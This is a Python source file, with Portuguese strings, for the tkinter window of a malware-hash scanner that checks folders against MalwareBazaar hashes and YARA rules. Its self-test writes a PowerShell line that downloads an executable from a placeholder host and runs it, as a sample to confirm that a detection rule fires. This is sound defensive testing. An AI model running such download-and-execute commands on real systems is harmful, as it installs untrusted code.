"""Janela do agente (tkinter, que já vem com o Python)."""

import queue
import sys
import threading
import tkinter as tk
import webbrowser
from pathlib import Path
from tkinter import filedialog, messagebox, ttk

from .. import __version__
from ..credentials import delete_key, load_key, save_key
from . import core

SEV_ORDER = {"high": 0, "medium": 1, "low": 2, "info": 3}


class KeyDialog(tk.Toplevel):
    """Pede a Auth-Key do abuse.ch."""

    def __init__(self, parent, first_run: bool):
        super().__init__(parent)
        self.title("Chave do abuse.ch")
        self.resizable(False, False)
        self.transient(parent)
        self.result: str | None = None
        pad = {"padx": 14, "pady": 6}

        intro = ("Para comparar seus arquivos com a lista de malwares do MalwareBazaar, "
                 "o hashscan precisa de uma Auth-Key gratuita do abuse.ch.\n\n"
                 "A chave fica salva só neste computador, criptografada pelo Windows.")
        if first_run:
            intro += "\nVocê pode pular e usar só as regras YARA por enquanto."
        ttk.Label(self, text=intro, wraplength=420, justify="left").pack(anchor="w", **pad)
        ttk.Button(self, text="Criar minha chave grátis (auth.abuse.ch)",
                   command=lambda: webbrowser.open("https://auth.abuse.ch/")).pack(anchor="w", **pad)

        self.var = tk.StringVar()
        self.entry = ttk.Entry(self, textvariable=self.var, show="•", width=56)
        self.entry.pack(anchor="w", **pad)
        self.show = tk.BooleanVar()
        ttk.Checkbutton(self, text="Mostrar", variable=self.show,
                        command=lambda: self.entry.config(show="" if self.show.get() else "•")
                        ).pack(anchor="w", padx=14)

        row = ttk.Frame(self)
        row.pack(fill="x", padx=14, pady=12)
        ttk.Button(row, text="Salvar", command=self._ok).pack(side="right")
        ttk.Button(row, text="Agora não", command=self.destroy).pack(side="right", padx=6)
        self.bind("<Return>", lambda e: self._ok())
        self.entry.focus_set()
        self.grab_set()

    def _ok(self):
        key = self.var.get().strip()
        if not key:
            messagebox.showwarning("Chave vazia", "Cole a chave ou clique em 'Agora não'.", parent=self)
            return
        self.result = key
        self.destroy()


class AgentApp:
    def __init__(self, root: tk.Tk):
        self.root = root
        self.cfg = core.load_config()
        self.events: queue.Queue = queue.Queue()
        self.busy = False
        self.last_link: str | None = None
        self.last_report_path: Path | None = None

        root.title(f"hashscan · agente {__version__}")
        root.geometry("820x560")
        root.minsize(640, 420)

        top = ttk.Frame(root, padding=12)
        top.pack(fill="x")
        ttk.Label(top, text="Pasta:").pack(side="left")
        self.folder = tk.StringVar(value=self.cfg.get("last_folder", ""))
        ttk.Entry(top, textvariable=self.folder).pack(side="left", fill="x", expand=True, padx=6)
        ttk.Button(top, text="Escolher…", command=self.choose).pack(side="left")

        bar = ttk.Frame(root, padding=(12, 0))
        bar.pack(fill="x")
        self.btn_scan = ttk.Button(bar, text="Escanear", command=self.start_scan)
        self.btn_scan.pack(side="left")
        self.btn_db = ttk.Button(bar, text="Atualizar base", command=self.start_update)
        self.btn_db.pack(side="left", padx=6)
        self.btn_panel = ttk.Button(bar, text="Abrir no painel", command=self.open_panel,
                                    state="disabled")
        self.btn_panel.pack(side="left")
        ttk.Button(bar, text="Chave abuse.ch…", command=self.change_key).pack(side="right")

        opts = ttk.Frame(root, padding=(12, 6))
        opts.pack(fill="x")
        self.open_after = tk.BooleanVar(value=self.cfg.get("open_panel", True))
        ttk.Checkbutton(opts, text="Abrir o painel ao terminar", variable=self.open_after,
                        command=self._save_opts).pack(side="left")
        self.mask = tk.BooleanVar(value=self.cfg.get("mask_paths", True))
        ttk.Checkbutton(opts, text="Esconder o nome de usuário nos caminhos", variable=self.mask,
                        command=self._save_opts).pack(side="left", padx=12)

        self.status = tk.StringVar()
        ttk.Label(root, textvariable=self.status, padding=(12, 0)).pack(anchor="w")
        self.progress = ttk.Progressbar(root, mode="indeterminate")
        self.progress.pack(fill="x", padx=12, pady=6)

        self.log = tk.Text(root, height=18, wrap="none", font=("Consolas", 10))
        self.log.pack(fill="both", expand=True, padx=12, pady=(0, 12))
        self.log.tag_config("high", foreground="#c62828")
        self.log.tag_config("medium", foreground="#e67e00")
        self.log.tag_config("info", foreground="#1565c0")
        self.log.tag_config("dim", foreground="#777777")
        self.log.config(state="disabled")

        self.refresh_status()
        self.write("Pronto. Escolha uma pasta e clique em Escanear.\n", "dim")
        root.after(100, self._poll)
        if load_key() is None:
            root.after(300, lambda: self.change_key(first_run=True))

    # --- utilidades ----------------------------------------------------------
    def write(self, text: str, tag: str | None = None):
        self.log.config(state="normal")
        self.log.insert("end", text, tag)
        self.log.see("end")
        self.log.config(state="disabled")

    def refresh_status(self):
        count, updated = core.db_status()
        base = (f"Base: {count:,} hashes (atualizada em {updated[:16].replace('T', ' ')} UTC)"
                .replace(",", ".") if count else "Base: vazia (só regras YARA)")
        key = "chave salva" if load_key() else "sem chave"
        self.status.set(f"{base} · abuse.ch: {key}")

    def _save_opts(self):
        self.cfg["open_panel"] = self.open_after.get()
        self.cfg["mask_paths"] = self.mask.get()
        core.save_config(self.cfg)

    def set_busy(self, busy: bool):
        self.busy = busy
        state = "disabled" if busy else "normal"
        self.btn_scan.config(state=state)
        self.btn_db.config(state=state)
        (self.progress.start if busy else self.progress.stop)(12)

    def run_in_thread(self, func, *args):
        def target():
            try:
                self.events.put(("done", func(*args)))
            except Exception as e:  # mostra o erro na janela, não derruba o app
                self.events.put(("error", e))
        self.set_busy(True)
        threading.Thread(target=target, daemon=True).start()

    def _poll(self):
        try:
            while True:
                kind, value = self.events.get_nowait()
                if kind == "file":
                    self.status.set(value)
                elif kind == "done":
                    self.set_busy(False)
                    value()
                elif kind == "error":
                    self.set_busy(False)
                    self.refresh_status()
                    self.write(f"\nErro: {value}\n", "high")
                    messagebox.showerror("hashscan", str(value))
        except queue.Empty:
            pass
        self.root.after(100, self._poll)

    # --- ações ---------------------------------------------------------------
    def choose(self):
        folder = filedialog.askdirectory(initialdir=self.folder.get() or str(Path.home()))
        if folder:
            self.folder.set(folder)

    def change_key(self, first_run: bool = False):
        dlg = KeyDialog(self.root, first_run)
        self.root.wait_window(dlg)
        if dlg.result:
            save_key(dlg.result)
            self.refresh_status()
            if messagebox.askyesno("hashscan", "Chave salva. Baixar a lista de hashes agora?"):
                self.start_update()
        elif not first_run and load_key() and messagebox.askyesno(
                "hashscan", "Apagar a chave salva neste computador?"):
            delete_key()
            self.refresh_status()

    def start_update(self):
        key = load_key()
        if not key:
            self.change_key()
            return
        self.write("\nBaixando a lista do MalwareBazaar (últimas 48h)…\n", "dim")

        def work():
            new, total = core.update_db(key, "recent")
            def finish():
                self.write(f"{new} hash(es) novo(s). Base com {total} hash(es).\n")
                self.refresh_status()
            return finish
        self.run_in_thread(work)

    def start_scan(self):
        folder = Path(self.folder.get().strip())
        if not folder.exists():
            messagebox.showwarning("hashscan", f"A pasta não existe:\n{folder}")
            return
        self.cfg["last_folder"] = str(folder)
        core.save_config(self.cfg)
        self.btn_panel.config(state="disabled")
        self.write(f"\nEscaneando {folder}…\n", "dim")
        counter = {"n": 0}

        def on_file(result):
            counter["n"] += 1
            if counter["n"] % 25 == 0:
                self.events.put(("file", f"{counter['n']} arquivo(s)… {result.path}"))

        def work():
            report, elapsed = core.run_scan(folder, on_file)
            path = core.save_report(report, elapsed)
            link = core.panel_link(report, elapsed, self.cfg)
            return lambda: self.scan_finished(report, elapsed, path, link)
        self.run_in_thread(work)

    def scan_finished(self, report, elapsed, path, link):
        self.refresh_status()
        flagged = sorted(report.flagged, key=lambda f: min(
            SEV_ORDER.get(x.get("severity"), 9) for x in f.findings))
        for f in flagged:
            for x in f.findings:
                sev = x.get("severity", "?")
                self.write(f"[!] {sev.upper():<6} ", sev)
                self.write(f"{f.path}\n         {x['detail']}\n")
        s = report.to_dict()["summary"]
        self.write(f"\n{s['scanned']} arquivo(s) em {elapsed:.1f} s, {s['skipped']} ignorado(s), "
                   f"{s['flagged']} suspeito(s).\nRelatório salvo em {path}\n")
        self.last_link, self.last_report_path = link, path
        self.btn_panel.config(state="normal")
        if self.open_after.get():
            self.open_panel()

    def open_panel(self):
        if self.last_link is None and self.last_report_path:
            messagebox.showinfo(
                "hashscan",
                "O resultado é grande demais para abrir direto.\n"
                f"No painel, arraste o arquivo:\n{self.last_report_path}")
        core.open_panel(self.last_link, self.cfg)


def selftest() -> int:
    """Usado no build: confere se regras e scan funcionam dentro do .exe."""
    import tempfile
    from ..yara_engine import YaraEngine
    engine = YaraEngine()
    with tempfile.TemporaryDirectory() as tmp:
        f = Path(tmp) / "x.ps1"
        f.write_text("Invoke-WebRequest https://exemplo.invalid/a -OutFile a.exe\nStart-Process a.exe")
        ok = any(x["rule"].endswith("Script_Download_And_Execute") for x in engine.scan_file(f))
    return 0 if ok and len(engine.list_rules()) >= 4 else 1


def main() -> None:
    if "--selftest" in sys.argv:
        sys.exit(selftest())
    root = tk.Tk()
    try:
        ttk.Style(root).theme_use("vista")
    except tk.TclError:
        pass
    AgentApp(root)
    root.mainloop()


if __name__ == "__main__":
    main()
